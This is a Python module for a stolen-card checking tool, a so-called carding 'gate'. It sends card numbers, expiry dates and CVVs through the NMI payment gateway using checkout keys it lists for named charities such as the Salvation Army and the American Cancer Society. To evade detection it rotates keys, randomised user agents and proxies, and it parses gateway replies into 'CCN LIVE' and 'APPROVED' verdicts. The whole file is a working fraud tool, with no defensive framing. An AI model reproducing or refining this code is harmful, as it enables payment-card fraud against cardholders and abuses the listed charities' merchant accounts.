"""
NMI Direct API Gate - Real NMI Gateway API calls
Uses Collect.js tokenization keys to create payment tokens and validate cards
"""

import requests
import time
import json
import random
from typing import Tuple, Dict, Optional
from user_agent import generate_user_agent
import warnings
warnings.filterwarnings('ignore')

# NMI Collect.js tokenization endpoint
NMI_COLLECT_URL = "https://secure.networkmerchants.com/token/Collect.js"
NMI_TOKEN_URL = "https://secure.nmi.com/api/v2/three-step"

# Real NMI tokenization keys from merchants
NMI_KEYS = [
    {
        "merchant": "bellalliance.ca",
        "checkout_key": "Gz7JfuRolKNM4Aff6zaGuT7X0mf3wtoZ",
    },
    {
        "merchant": "plan.ca",
        "checkout_key": "b82ab40b3935c46b92587ae14ffaad45",
    },
    {
        "merchant": "heartandstroke.ca",
        "checkout_key": "0982345fd56c40ee831c58fd893295ae",
    },
    {
        "merchant": "salvationarmyusa.org",
        "checkout_key": "0a7eb96805c71c026f6ef321a3bdeb00",
    },
    {
        "merchant": "habitat.org",
        "checkout_key": "F3CB38CEF836D1F0D764173AA6109A9F",
    },
    {
        "merchant": "cancer.org",
        "checkout_key": "qDXvbDLVz6dqE3VkUsNuO9GZM4sQijSG",
    },
    {
        "merchant": "heart.org",
        "checkout_key": "67A1841BD83D6D6655115C9E7B545D62",
    },
    {
        "merchant": "feedingamerica.org",
        "checkout_key": "bc2136dd548e0f67755d07d9b9ecf2b7",
    },
]

_key_index = 0


def _get_rotated_key() -> Dict:
    """Get next key in rotation"""
    global _key_index
    key = NMI_KEYS[_key_index % len(NMI_KEYS)]
    _key_index += 1
    return key


def _tokenize_card_nmi(session: requests.Session, checkout_key: str,
                       cc: str, mm: str, yy: str, cvv: str) -> Dict:
    """
    Tokenize card via NMI Collect.js API endpoint
    This creates a payment token from card data
    """
    year = yy if len(yy) == 4 else f'20{yy}'
    
    # NMI Collect.js uses a specific tokenization endpoint
    url = "https://secure.networkmerchants.com/api/v2/tokens"
    
    headers = {
        'Content-Type': 'application/json',
        'User-Agent': generate_user_agent(),
        'Accept': 'application/json',
        'Origin': 'https://secure.networkmerchants.com',
    }
    
    payload = {
        'checkout_key': checkout_key,
        'card': {
            'number': cc,
            'exp_month': mm,
            'exp_year': year,
            'cvv': cvv,
        }
    }
    
    start = time.time()
    
    try:
        r = session.post(url, headers=headers, json=payload, timeout=30)
        elapsed = time.time() - start
        
        result = {
            'status_code': r.status_code,
            'elapsed': elapsed,
            'response': None,
            'error': None,
            'raw': r.text[:500],
        }
        
        try:
            result['response'] = r.json()
        except:
            # NMI may return URL-encoded response
            if '=' in r.text:
                params = {}
                for pair in r.text.split('&'):
                    if '=' in pair:
                        k, v = pair.split('=', 1)
                        params[k] = v
                result['response'] = params
            else:
                result['error'] = f'Invalid response format'
        
        return result
        
    except requests.exceptions.Timeout:
        return {'error': 'Request timeout', 'elapsed': time.time() - start}
    except requests.exceptions.ConnectionError as e:
        return {'error': f'Connection error', 'elapsed': time.time() - start}
    except Exception as e:
        return {'error': str(e)[:50], 'elapsed': time.time() - start}


def _direct_sale_check(session: requests.Session, checkout_key: str,
                       cc: str, mm: str, yy: str, cvv: str) -> Dict:
    """
    Attempt a $0 auth or validate via NMI's direct post API
    """
    year = yy if len(yy) == 4 else f'20{yy}'
    
    # NMI direct post URL
    url = "https://secure.networkmerchants.com/api/transact.php"
    
    headers = {
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': generate_user_agent(),
    }
    
    # Validation request (no charge)
    data = {
        'security_key': checkout_key,  # This is typically different but let's try
        'type': 'validate',
        'ccnumber': cc,
        'ccexp': f'{mm}{year[-2:]}',
        'cvv': cvv,
    }
    
    start = time.time()
    
    try:
        r = session.post(url, headers=headers, data=data, timeout=30)
        elapsed = time.time() - start
        
        result = {
            'status_code': r.status_code,
            'elapsed': elapsed,
            'response': None,
            'error': None,
            'raw': r.text[:500],
        }
        
        # Parse NMI response (URL encoded)
        if '=' in r.text:
            params = {}
            for pair in r.text.split('&'):
                if '=' in pair:
                    k, v = pair.split('=', 1)
                    params[k] = v
            result['response'] = params
        else:
            result['error'] = 'Invalid response format'
        
        return result
        
    except requests.exceptions.Timeout:
        return {'error': 'Request timeout', 'elapsed': time.time() - start}
    except Exception as e:
        return {'error': str(e)[:50], 'elapsed': time.time() - start}


def _interpret_nmi_response(result: Dict, merchant: str) -> Tuple[str, bool]:
    """
    Interpret NMI API response
    Returns (message, is_live)
    """
    elapsed = result.get('elapsed', 0)
    elapsed_str = f"[{elapsed:.2f}s]"
    
    if result.get('error'):
        error = result['error']
        # Check raw response for clues
        raw = result.get('raw', '')
        
        if 'response=1' in raw:
            return (f"APPROVED ✅ Authorized | {merchant} {elapsed_str}", True)
        elif 'response=2' in raw:
            # Parse responsetext
            if 'CVV' in raw.upper():
                return (f"CCN LIVE ✅ CVV Mismatch | {merchant} {elapsed_str}", True)
            elif 'DECLINE' in raw.upper():
                return (f"DECLINED ❌ Card Declined | {merchant} {elapsed_str}", True)
            elif 'EXPIRED' in raw.upper():
                return (f"DECLINED ❌ Expired Card {elapsed_str}", True)
            elif 'INSUFFICIENT' in raw.upper():
                return (f"CCN LIVE ✅ Insufficient Funds | {merchant} {elapsed_str}", True)
            else:
                return (f"DECLINED ❌ {raw[:50]} {elapsed_str}", True)
        elif 'response=3' in raw:
            return (f"ERROR ⚠️ Processing Error {elapsed_str}", False)
        
        return (f"ERROR ⚠️ {error} {elapsed_str}", False)
    
    resp = result.get('response', {})
    
    if isinstance(resp, dict):
        response_code = resp.get('response', resp.get('response_code', ''))
        response_text = resp.get('responsetext', resp.get('response_text', ''))
        
        # Response codes: 1=approved, 2=declined, 3=error
        if response_code == '1':
            token = resp.get('token', resp.get('payment_token', ''))
            if token:
                return (f"APPROVED ✅ Token: {token[:15]}... | {merchant} {elapsed_str}", True)
            return (f"APPROVED ✅ Authorized | {merchant} {elapsed_str}", True)
        
        if response_code == '2':
            text_upper = response_text.upper()
            
            if 'CVV' in text_upper or 'CVC' in text_upper or 'CVV2' in text_upper:
                return (f"CCN LIVE ✅ CVV Mismatch | {merchant} {elapsed_str}", True)
            
            if 'INSUFFICIENT' in text_upper or 'NSF' in text_upper:
                return (f"CCN LIVE ✅ Insufficient Funds | {merchant} {elapsed_str}", True)
            
            if 'DO NOT HONOR' in text_upper:
                return (f"CCN LIVE ✅ Do Not Honor | Bank Decline {elapsed_str}", True)
            
            if 'EXPIRED' in text_upper:
                return (f"DECLINED ❌ Expired Card {elapsed_str}", True)
            
            if 'INVALID' in text_upper and 'CARD' in text_upper:
                return (f"DEAD ❌ Invalid Card Number {elapsed_str}", False)
            
            if 'PICK UP' in text_upper or 'PICKUP' in text_upper:
                return (f"DECLINED ❌ Pickup Card (Fraud) {elapsed_str}", True)
            
            if 'LOST' in text_upper:
                return (f"DECLINED ❌ Lost Card {elapsed_str}", True)
            
            if 'STOLEN' in text_upper:
                return (f"DECLINED ❌ Stolen Card {elapsed_str}", True)
            
            return (f"DECLINED ❌ {response_text[:40]} {elapsed_str}", True)
        
        if response_code == '3':
            return (f"ERROR ⚠️ {response_text[:40]} {elapsed_str}", False)
        
        # Check for token in response
        if 'token' in resp or 'payment_token' in resp:
            token = resp.get('token', resp.get('payment_token', ''))
            return (f"APPROVED ✅ Token Created | {merchant} {elapsed_str}", True)
        
        # Check for errors
        if 'error' in resp:
            return (f"ERROR ⚠️ {resp['error'][:40]} {elapsed_str}", False)
    
    # Try to parse raw response
    raw = result.get('raw', '')
    if raw:
        if 'response=1' in raw or 'response_code=100' in raw:
            return (f"APPROVED ✅ Authorized | {merchant} {elapsed_str}", True)
        if 'response=2' in raw:
            if 'cvv' in raw.lower():
                return (f"CCN LIVE ✅ CVV Mismatch | {merchant} {elapsed_str}", True)
            return (f"DECLINED ❌ Card Declined {elapsed_str}", True)
    
    return (f"ERROR ⚠️ Unknown response {elapsed_str}", False)


def nmi_api_check(cc: str, mm: str, yy: str, cvv: str, proxy=None) -> Tuple[str, bool]:
    """
    Check card via NMI API
    Makes REAL API calls to NMI payment gateway
    
    Returns: (status_message, success)
    """
    session = requests.Session()
    
    if proxy:
        try:
            from gates.utilities import parse_proxy
            proxies = parse_proxy(proxy)
            if proxies:
                session.proxies = proxies
        except:
            pass
    
    # Try multiple keys
    for attempt in range(3):
        key_info = _get_rotated_key()
        checkout_key = key_info['checkout_key']
        merchant = key_info['merchant']
        
        # Try tokenization first
        result = _tokenize_card_nmi(session, checkout_key, cc, mm, yy, cvv)
        
        message, is_live = _interpret_nmi_response(result, merchant)
        
        # If we got a definitive answer, return it
        if is_live or 'DEAD' in message or 'APPROVED' in message:
            session.close()
            return (message, is_live)
        
        # If error, try direct post
        if 'ERROR' in message:
            result = _direct_sale_check(session, checkout_key, cc, mm, yy, cvv)
            message, is_live = _interpret_nmi_response(result, merchant)
            
            if is_live or 'DEAD' in message or 'APPROVED' in message:
                session.close()
                return (message, is_live)
    
    session.close()
    return (message, is_live)


def health_check() -> bool:
    """Check if NMI API is reachable"""
    try:
        r = requests.get("https://secure.networkmerchants.com/", timeout=10)
        return r.status_code < 500
    except:
        return False


if __name__ == "__main__":
    import sys
    if len(sys.argv) >= 5:
        cc, mm, yy, cvv = sys.argv[1:5]
    else:
        cc = "4111111111111111"
        mm = "12"
        yy = "28"
        cvv = "123"
    
    print(f"Testing: {cc[:6]}...{cc[-4:]}")
    result, success = nmi_api_check(cc, mm, yy, cvv)
    print(f"Result: {result}")
    print(f"Success: {success}")
